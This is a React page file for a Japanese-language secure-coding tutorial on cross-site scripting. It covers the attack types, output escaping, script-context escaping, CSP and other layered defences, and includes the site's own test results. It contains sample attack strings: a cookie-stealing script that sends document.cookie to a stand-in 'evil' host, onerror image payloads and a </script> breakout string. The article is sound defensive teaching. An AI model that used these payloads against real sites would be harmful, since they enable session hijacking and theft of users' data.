import Link from "next/link";
import {
  ArticleFaq,
  Checklist,
  Code,
  Figure,
  KeyPoints,
  OperatorNote,
  ReadingLayout,
  Sources,
  TryTool,
  Verified,
} from "../../_components/ReadingLayout";
import { getArticle } from "@/lib/articles";

const article = getArticle("security", "xss")!;

export default function Page() {
  return (
    <ReadingLayout
      article={article}
      related={["http-security-headers", "csrf", "cors-same-origin", "owasp-top-10"]}
      lede={
        <p>
          検索結果、コメント、プロフィール欄など、ユーザーが入力した文字列を画面に表示する機能を作るなら、XSS は必ず向き合う脆弱性です。この記事では、XSS の3つの種類と、実装で効く対策を効く順に、危険な書き方と安全な書き方を並べて説明します。
        </p>
      }
    >
      <KeyPoints>
        <li>
          XSS の原因は、入力された値を、出力先（HTML の本文・属性・JavaScript など）に合わせてエスケープせずに出力したことです。
        </li>
        <li>
          対策の中心は、出力するときのエスケープです。React などのフレームワークは自動でエスケープするので、それを外す API（<code>dangerouslySetInnerHTML</code> など）を使う箇所を重点的に確認します。
        </li>
        <li>
          エスケープが漏れたときに備えて、CSP と Cookie の <code>HttpOnly</code> を重ねます。
        </li>
      </KeyPoints>

      <h2>XSS とは何か</h2>
      <p>
        <strong>XSS（Cross-Site Scripting）</strong>は、攻撃者が用意した JavaScript を、被害者のブラウザ上で実行させる脆弱性です。被害者から見ると、正規のサイトの中でスクリプトが動いているようにしか見えません。そのため、Cookie の窃取、フォームの改ざん、本人になりすました操作など、さまざまな悪用につながります。
      </p>
      <p>
        古くから知られている脆弱性ですが、今も上位にあります。MITRE が公開している「2025 CWE Top 25」（危険なソフトウェアの弱点の順位）では、XSS（CWE-79）が前年に続いて1位でした。OWASP Top 10:2025 では、XSS は <strong>A05:2025 Injection</strong> に含まれます（Injection は2021年版の3位から5位に下がりました）。
      </p>

      <h2>3つの種類</h2>
      <p>
        XSS は、攻撃のスクリプトがどこを通ってページに入り込むかで、3種類に分けられます。図1で色を付けた枠が、スクリプトが HTML や DOM に入り込む場所です。そこが、対策を入れるべき場所でもあります。
      </p>
      <Figure
        caption={
          <>
            図1　XSS の3種類と、攻撃のスクリプトが入り込む場所（色付きの枠）。反射型と蓄積型はサーバーが作る HTML に、DOM-based はブラウザで動く JavaScript が書き換える DOM に入り込みます。
          </>
        }
      >
        <div className="reading-flow">
          <div className="reading-flow-lane">
            <p className="reading-flow-name">
              反射型<small>Reflected</small>
            </p>
            <ol className="reading-flow-steps">
              <li>攻撃者が、値にスクリプトを仕込んだ URL を被害者に踏ませる</li>
              <li className="is-hit">
                サーバーがその値を<strong>そのまま HTML に入れて</strong>返す
              </li>
              <li>被害者のブラウザが、正規サイトのスクリプトとして実行する</li>
            </ol>
          </div>
          <div className="reading-flow-lane">
            <p className="reading-flow-name">
              蓄積型<small>Stored</small>
            </p>
            <ol className="reading-flow-steps">
              <li>攻撃者が、スクリプト入りのコメントなどを投稿する</li>
              <li className="is-hit">
                サーバーが保存し、<strong>閲覧した人全員の HTML に入れて</strong>返す
              </li>
              <li>閲覧した人のブラウザで実行される</li>
            </ol>
          </div>
          <div className="reading-flow-lane">
            <p className="reading-flow-name">
              DOM-based<small>DOM ベース</small>
            </p>
            <ol className="reading-flow-steps">
              <li>攻撃者が、値にスクリプトを仕込んだ URL を被害者に踏ませる</li>
              <li>
                サーバーは値を HTML に入れない（<code>#</code> 以降の値は、サーバーに送られもしない）
              </li>
              <li className="is-hit">
                ページ内の JavaScript が値を<strong>
                  <code>innerHTML</code> などで DOM に書き込み
                </strong>
                、実行される
              </li>
            </ol>
          </div>
        </div>
      </Figure>

      <table className="reading-table reading-table--stack">
        <caption>表1　XSS の3種類の比較</caption>
        <thead>
          <tr>
            <th scope="col">種類</th>
            <th scope="col">経路</th>
            <th scope="col">典型例</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <th scope="row">反射型（Reflected）</th>
            <td data-label="経路">URL パラメータが、その場でレスポンスに反映される</td>
            <td data-label="典型例">検索結果ページのキーワード表示</td>
          </tr>
          <tr>
            <th scope="row">蓄積型（Stored）</th>
            <td data-label="経路">DB などに保存され、ほかのユーザーにも配信される</td>
            <td data-label="典型例">掲示板のコメント、SNS の投稿</td>
          </tr>
          <tr>
            <th scope="row">DOM-based</th>
            <td data-label="経路">ブラウザ側の JavaScript が DOM を書き換える時点</td>
            <td data-label="典型例">
              <code>location.hash</code> を <code>innerHTML</code> に代入
            </td>
          </tr>
        </tbody>
      </table>
      <p>
        影響範囲がもっとも広いのは、不特定多数を巻き込む蓄積型です。反射型は被害者にリンクを踏ませる手間がかかりますが、正規のドメインの上でスクリプトが動く点は同じなので、危険度は変わりません。
      </p>
      <p>
        DOM-based は、サーバー側の調査で見落とされやすい種類です。値が URL の <code>#</code> 以降にある場合、その部分はサーバーに送られないため、サーバーのログにも残りません。
      </p>

      <h2>攻撃の流れを例で見る</h2>
      <p>
        ユーザーが入力した検索語 <code>q</code> を、そのまま HTML に埋め込んで返すサーバーがあったとします。
      </p>
      <Code label="サーバー側のテンプレート" tone="bad">
        {`<p>検索結果: \${q}</p>`}
      </Code>
      <p>攻撃者は、次のような URL を被害者に踏ませます。</p>
      <Code label="攻撃に使われる URL のクエリ部分">
        {"?q=<script>fetch(`https://evil/?c=${document.cookie}`)</script>"}
      </Code>
      <p>
        すると、被害者のブラウザで <code>&lt;script&gt;</code> が実行され、<code>document.cookie</code> が攻撃者のサーバーに送られます。Cookie に <code>HttpOnly</code> 属性が付いていなければ、セッションはそのまま乗っ取られます。
      </p>
      <p>
        同じ値を、HTML として特別な意味を持つ文字をエスケープしてから埋め込めば、ブラウザはただの文字列として表示するだけになります。
      </p>
      <Code label="エスケープしてから埋め込む（仕組みを見るための最小の例）" tone="good">
        {`function escapeHtml(s) {
  return s
    .replace(/&/g, "&amp;") // & は最初に置き換える
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

const html = \`<p>検索結果: \${escapeHtml(q)}</p>\`;`}
      </Code>
      <p>
        <code>&amp;</code> を最初に置き換えるのは、後から置き換えると、先に作った <code>&amp;lt;</code> などの <code>&amp;</code> まで二重に変換してしまうからです。実際の開発では、このような関数を自分で書くより、次の節で説明するテンプレートエンジンの自動エスケープに任せるのが基本です。
      </p>

      <h2>対策1：出力するときにエスケープする</h2>
      <p>
        XSS 対策の中心は、<strong>値を HTML として出力する瞬間に、エスケープすること</strong>です。「入力を受け付けるときに危険な文字を弾く」方法では防ぎきれません（理由は「よくある誤解」の節で説明します）。
      </p>
      <p>HTML の本文に値を入れる場合、最低限エスケープすべき文字は次の5つです。</p>
      <table className="reading-table">
        <caption>表2　HTML の本文でエスケープする5文字</caption>
        <thead>
          <tr>
            <th scope="col">文字</th>
            <th scope="col">エンティティ</th>
            <th scope="col">役割</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td><code>&lt;</code></td>
            <td><code>&amp;lt;</code></td>
            <td>タグの開始として解釈されないようにする</td>
          </tr>
          <tr>
            <td><code>&gt;</code></td>
            <td><code>&amp;gt;</code></td>
            <td>タグの終了として解釈されないようにする</td>
          </tr>
          <tr>
            <td><code>&amp;</code></td>
            <td><code>&amp;amp;</code></td>
            <td>エンティティの始まりとして解釈されないようにする</td>
          </tr>
          <tr>
            <td><code>&quot;</code></td>
            <td><code>&amp;quot;</code></td>
            <td>属性値を途中で閉じられないようにする</td>
          </tr>
          <tr>
            <td><code>&#39;</code></td>
            <td><code>&amp;#39;</code></td>
            <td>
              属性値を途中で閉じられないようにする（HTML5 では <code>&amp;apos;</code> も使える）
            </td>
          </tr>
        </tbody>
      </table>

      <TryTool toolSlug="html-entity" title="攻撃に使われる文字列を、5文字だけエスケープするとどうなるか">
        <p>
          HTML Entity Encoder / Decoder の「minimal」は、表2の5文字だけをエスケープします。画像の読み込みエラーを利用する典型的な攻撃の文字列を入れると、次のように変換されました。
        </p>
        <Code label="入力（34文字）">{`<img src=x onerror="alert('XSS')">`}</Code>
        <Code label="minimal の出力（58バイト）">
          {"&lt;img src=x onerror=&quot;alert(&#39;XSS&#39;)&quot;&gt;"}
        </Code>
        <p>
          <code>&lt;</code> が <code>&amp;lt;</code> になったことで、ブラウザはこれを <code>&lt;img&gt;</code> タグとして解釈しなくなります。<code>onerror</code> などの英数字は変わりませんが、タグとして解釈されない以上、実行されることはありません。
        </p>
      </TryTool>

      <OperatorNote>
        <p>
          secutils には、入力した文字列をそのまま結果として表示するツールが少なくありません。作り始めたころは、普通の文字列を入れて普通の文字列として表示することしか考えていませんでした。XSS について調べるうちに、<code>&lt;script&gt;</code> のような分かりやすいものだけでなく、HTML のタグや属性として解釈されてしまうケースまで考える必要があると気づきました。
        </p>
        <p>
          ただ、攻撃用の文字列を各ツールに入れて確かめることは、これまでツールごとにはしていませんでした。この記事の更新にあわせて全ツールでまとめて確かめたので、その結果をすぐ下に載せています。セキュリティツールのサイトは、攻撃用の文字列を入力されやすいサイトでもあります。「入力値はすべて信用しない」という原則を、ほかのサイトを作るとき以上に意識しています。
        </p>
      </OperatorNote>
      <Verified when="2026年12月26日" env="secutils のソースコード全体、qrcode ライブラリ 1.5.4（Node.js 24）、手元で起動した secutils（Chrome 159）">
        <p>
          このサイトのソースコードで、エスケープを外す書き方（<code>dangerouslySetInnerHTML</code>・<code>innerHTML</code>・<code>insertAdjacentHTML</code>・<code>document.write</code>・<code>eval</code>）を検索したところ、利用者の入力が関わる箇所は QR Code Generator の1か所だけでした。生成した QR コードの SVG を表示するところです。そこで、<code>{`"><script>alert(1)</script><img src=x onerror=alert(1)>`}</code> を QR コードにしてみると、出力された SVG に入力の文字列は一切含まれず、図形（path）だけでした。色の指定に同じ文字列を混ぜると、ライブラリが「正しい16進数の色ではない」としてエラーにしました。入力がそのまま HTML になる経路は見つかりませんでした。
        </p>
        <p>
          続けて、手元で起動した secutils の全34ツールで、入力欄すべてに攻撃用の文字列を入れ、変換・デコードなどのボタンも押して確かめました。入れたのは、HTML として解釈されると画像の読み込みエラーでスクリプトが動くタグ（<code>{`<img src=x onerror=...>`}</code>）などを含む文字列と、それを Base64・URL エンコード・JWT・JSON・YAML に包んだものです。デコードした結果に攻撃用のタグが現れる場合も試すためです。EXIF Viewer には、カメラの機種名や作成者の欄に同じ文字列を書き込んだ画像を読み込ませました。結果は、どのツールでもスクリプトは動かず、ページに <code>&lt;img&gt;</code> などのタグが差し込まれることもありませんでした。EXIF の値も、ただの文字として表示されました。なお、同じ文字列を <code>innerHTML</code> でページに直接差し込むとスクリプトが動くことも確かめており、確かめ方そのものは働いています。
        </p>
      </Verified>

      <h3>テンプレートエンジンは自動でエスケープする</h3>
      <p>
        いまの主なテンプレートエンジンは、標準で自動エスケープします。React の JSX、Vue、Svelte、Go の <code>html/template</code>、Django、Rails の ERB（<code>&lt;%= %&gt;</code>）などです。そのため実務では、<strong>自動エスケープを無効にする API を使う箇所</strong>を重点的に確認するのが効率的です。
      </p>
      <ul>
        <li>
          React：<code>dangerouslySetInnerHTML</code>
        </li>
        <li>
          Vue：<code>v-html</code>
        </li>
        <li>
          Svelte：<code>{"{@html ...}"}</code>
        </li>
        <li>
          Rails：<code>raw</code>、<code>html_safe</code>
        </li>
        <li>
          Django：<code>|safe</code> フィルタ、<code>mark_safe</code>
        </li>
        <li>
          jQuery：<code>.html()</code>
        </li>
        <li>
          素の DOM：<code>element.innerHTML = ...</code>
        </li>
      </ul>

      <OperatorNote>
        <p>
          secutils は React で作っているので、JSX で表示する値が自動でエスケープされることも、作りながら理解しました。それを知って「React だから安全」と油断しかけたこともあります。実際には <code>dangerouslySetInnerHTML</code> を使えば話は変わりますし、外部の HTML を扱う部分には別の注意が要ります。React がどこまで守ってくれて、どこから先は自分の責任なのかを意識するようになりました。
        </p>
      </OperatorNote>

      <h3>HTML 以外の場所では、別のエスケープが要る</h3>
      <p>
        表2の5文字は、HTML の本文に値を入れるときのルールです。<code>&lt;script&gt;</code> の中の JavaScript や、URL の中など、出力先（文脈）が変われば必要なエスケープも変わります。
      </p>
      <p>
        よくあるのが、サーバー側のテンプレートで、<code>&lt;script&gt;</code> の中の JavaScript に値を埋め込む場面です。<code>JSON.stringify</code> で文字列にすれば安全に見えますが、これだけでは防げません。
      </p>
      <Code label="サーバー側のテンプレート" tone="bad">
        {`<script>
  var x = \${JSON.stringify(q)};
</script>`}
      </Code>
      <p>
        <code>JSON.stringify</code> は、JavaScript の文字列としては正しくエスケープします。しかし <code>&lt;/script&gt;</code> という並びは、そのまま残します。ブラウザは HTML を読む段階で、JavaScript の引用符の内側かどうかに関係なく、<code>&lt;/script&gt;</code> を見つけた時点でスクリプトを終わらせます。そのため、値に <code>&lt;/script&gt;</code> と HTML タグを入れられると、スクリプトの外に HTML を差し込まれてしまいます。
      </p>
      <Verified when="2026年12月12日" env="Chrome 158 の DOMParser">
        <p>
          値に <code>{"</script><img src=x onerror=alert(1)>"}</code> を入れて上のテンプレートで HTML を作り、ブラウザに解析させました。<code>&lt;script&gt;</code> の中身は <code>var x = &quot;</code> の9文字で途切れ、その後ろに <code>onerror</code> 付きの <code>&lt;img&gt;</code> 要素が1つ作られました。下の「安全」の書き方では、<code>&lt;img&gt;</code> 要素は作られず、JavaScript から読んだ値も元の文字列と一致しました。
        </p>
      </Verified>
      <Code label={"< を \\u003c に置き換えてから埋め込む"} tone="good">
        {`// JavaScript としては同じ文字列に戻るが、HTML の解析では </script> に見えなくなる
const json = JSON.stringify(q).replace(/</g, "\\u003c");`}
      </Code>
      <p>
        もう一つの方法は、値を HTML の <code>data-</code> 属性に入れ（属性値としてエスケープされます）、JavaScript から <code>dataset</code> で読み出すことです。OWASP のチートシートも、スクリプトの中に値を入れる場合は、JavaScript の文字列と、それを囲む HTML の両方の文脈に対応したエンコーダーを使うよう求めています。
      </p>

      <h2>対策2：CSP でスクリプトの出所を制限する</h2>
      <p>
        エスケープが漏れたときに被害を止める仕組みが、<strong>CSP（Content-Security-Policy）</strong>です。HTTP のレスポンスヘッダーで、「このページで実行してよいスクリプトの出所」をブラウザに宣言します。宣言にないスクリプトは、ページに入り込んでも実行されません。
      </p>
      <Code label="HTTP レスポンスヘッダーの例">
        {`Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-rAnd0m';
  object-src 'none';
  base-uri 'none'`}
      </Code>
      <p>設定するときのポイントは次の4つです。</p>
      <ul>
        <li>
          <code>script-src</code> で <code>&apos;unsafe-inline&apos;</code> を許可しない。許可すると、ページに入り込んだインラインスクリプトも実行されてしまい、XSS への防御はほとんど働かなくなります。
        </li>
        <li>
          インラインスクリプトが必要なら、<strong>nonce</strong> か <strong>hash</strong> で個別に許可する。nonce は、レスポンスのたびに予測できない値を新しく作ります（例の <code>rAnd0m</code> は説明用の値です）。
        </li>
        <li>
          <code>object-src &apos;none&apos;</code> で、<code>&lt;object&gt;</code> や <code>&lt;embed&gt;</code> で読み込むプラグイン（かつての Flash など）を経由した実行を止める。
        </li>
        <li>
          <code>base-uri &apos;none&apos;</code> で、<code>&lt;base&gt;</code> タグを差し込んで相対パスの読み込み先をすり替える攻撃を防ぐ。
        </li>
      </ul>
      <p>
        正直に書くと、このサイト（secutils.jp）の CSP は、この節で勧めている形になっていません。2026年12月26日にレスポンスヘッダーを確認したところ、<code>script-src</code> で <code>&apos;unsafe-inline&apos;</code> を許可していました。ページを静的に生成して配信しているため、レスポンスごとに nonce を埋め込めないことが理由です。その代わりに <code>object-src &apos;none&apos;</code>、<code>base-uri &apos;self&apos;</code>、<code>frame-ancestors &apos;none&apos;</code> を指定し、外部のスクリプトは必要な配信元だけに絞っています。
      </p>
      <TryTool toolSlug="csp-evaluator" title="自分のサイトの CSP が XSS を止められるか判定する">
        <p>
          CSP Evaluator に CSP を貼り付けると、<code>&apos;unsafe-inline&apos;</code> の有無、<code>base-uri</code> や <code>object-src</code> の書き忘れ、迂回されやすい配信元の許可などをディレクティブごとに指摘します。例として、このサイトの CSP を入れると「高」の指摘が1件出ます。
        </p>
      </TryTool>

      <h2>対策3：そのほかの防御を重ねる</h2>
      <ul>
        <li>
          <strong>Cookie に <code>HttpOnly</code> を付ける</strong>：JavaScript の <code>document.cookie</code> から読めなくなるため、Cookie を盗み出す型の攻撃は防げます。ただし、スクリプトがページの上で勝手に操作すること自体は防げません。
        </li>
        <li>
          <strong><code>X-Content-Type-Options: nosniff</code></strong>：ブラウザが中身からファイルの種類を推測する動き（MIME スニッフィング）を止め、画像などに見せかけたファイルをスクリプトとして実行させる攻撃を防ぎます。
        </li>
        <li>
          <strong>Trusted Types</strong>：<code>innerHTML</code> などへの代入を、決められた変換を通した値だけに制限します。Chrome と Edge は以前から対応しており、Firefox と Safari も対応したことで、MDN では2026年2月から「Baseline 2026」（主要ブラウザの最新版で使える）とされています。古いブラウザでは効かないので、追加の防御として使います。
        </li>
        <li>
          <strong>サニタイザライブラリ（DOMPurify など）</strong>：ブログのリッチエディタのように、HTML をそのまま表示する必要がある場面で、危険なタグや属性を取り除くために使います。
        </li>
      </ul>

      <h2>よくある誤解</h2>
      <h3>誤解1：入力をサニタイズすれば安全</h3>
      <p>
        「DB に入れる前に <code>&lt;</code> を消しておこう」という対策は、<strong>逆効果</strong>です。理由は3つあります。
      </p>
      <ul>
        <li>
          入力を受け付ける時点では、値がどこ（HTML の本文、属性、JavaScript、URL）に出力されるか分からないため、適切なエスケープを選べない。
        </li>
        <li>
          正しいデータまで壊してしまう（コメントに <code>1 &lt; 2</code> と書きたい場合など）。
        </li>
        <li>入力時のサニタイズに漏れがあると、後段の出力はすべて無防備になる。</li>
      </ul>
      <p>
        正しい原則は、<strong>入力はそのまま受け付けて、出力するときに文脈に合わせてエスケープする</strong>ことです。
      </p>
      <OperatorNote>
        <p>
          入力の時点でどれだけ文字列を弾いても、出力先の文脈（HTML の本文なのか、属性値なのか、JavaScript の文字列なのか）まで意識しないと防ぎきれない。これは、前に書いたように自分のツールに攻撃用の文字列を入れて確かめたときに、理屈だけでなく実感として分かったことです。
        </p>
      </OperatorNote>

      <h3>誤解2：HTTPS にすれば XSS も防げる</h3>
      <p>
        HTTPS が防ぐのは、通信の途中での盗聴と改ざんです。XSS はアプリケーションの中で起きる脆弱性なので、HTTPS とは関係がありません。HTTPS は前提として必要ですが、XSS 対策にはなりません。
      </p>

      <h3>誤解3：WAF を入れれば対策は終わり</h3>
      <p>
        WAF（Web Application Firewall）は、パターンに当てはまる疑わしいリクエストを遮断する仕組みです。パターンにない新しい書き方や難読化された文字列は通してしまうため、WAF だけには頼れません。対策の本筋は<strong>アプリケーション側のエスケープと多層防御</strong>で、WAF は修正までの時間を稼ぐためのものと考えます。
      </p>

      <h2>実装を見直すときのチェックリスト</h2>
      <p>この記事の内容を、コードレビューや実装前の確認で使える形にまとめました。</p>
      <Checklist>
        <li>ユーザーの入力を表示する箇所は、テンプレートエンジンの自動エスケープを通っている</li>
        <li>
          <code>dangerouslySetInnerHTML</code>・<code>v-html</code>・<code>innerHTML</code>・<code>html_safe</code> などを使う箇所を洗い出し、その値の出どころを確認した
        </li>
        <li>
          <code>&lt;script&gt;</code> の中や属性値、URL など、HTML の本文以外に値を入れる箇所では、その文脈に合ったエスケープをしている（<code>JSON.stringify</code> だけで済ませていない）
        </li>
        <li>HTML をそのまま表示する必要がある箇所では、DOMPurify などのサニタイザを通している</li>
        <li>
          CSP を設定し、<code>script-src</code> で <code>&apos;unsafe-inline&apos;</code> を許可していない
        </li>
        <li>
          セッション Cookie に <code>HttpOnly</code> を付け、<code>X-Content-Type-Options: nosniff</code> を返している
        </li>
        <li>入力時のサニタイズや WAF だけに頼っていない</li>
      </Checklist>
      <p>
        エスケープ結果を手元で確かめたいときは、
        <Link href="/tools/html-entity">HTML Entity Encoder / Decoder</Link>
        で、最小限（minimal）・名前付き・数値参照（10進・16進）の各レベルの変換を比べられます。CSP などのヘッダーは
        <Link href="/learn/security/http-security-headers">HTTP セキュリティヘッダーの解説</Link>
        で詳しく扱っています。
      </p>

      <ArticleFaq slug={article.slug} />

      <h2>参考資料</h2>
      <p>2026年12月12日に、各ページが公開されていることと、本文に引いた内容を確認しました。</p>
      <Sources
        items={[
          {
            title: "Cross Site Scripting Prevention Cheat Sheet",
            publisher: "OWASP Cheat Sheet Series",
            url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
            note: "エスケープする文字、JavaScript の文脈での扱い",
          },
          {
            title: "A05:2025 Injection",
            publisher: "OWASP Top 10:2025",
            url: "https://top10.owasp.org/2025/A05_2025-Injection",
            note: "XSS が Injection に含まれること、順位の変化",
          },
          {
            title: "2025 CWE Top 25 Most Dangerous Software Weaknesses",
            publisher: "MITRE",
            url: "https://cwe.mitre.org/top25/archive/2025/2025_cwe_top25.html",
            note: "CWE-79 の順位",
          },
          {
            title: "Content-Security-Policy (CSP) header",
            publisher: "MDN Web Docs",
            url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy",
          },
          {
            title: "Trusted Types API",
            publisher: "MDN Web Docs",
            url: "https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API",
            note: "ブラウザの対応状況",
          },
        ]}
      />
    </ReadingLayout>
  );
}
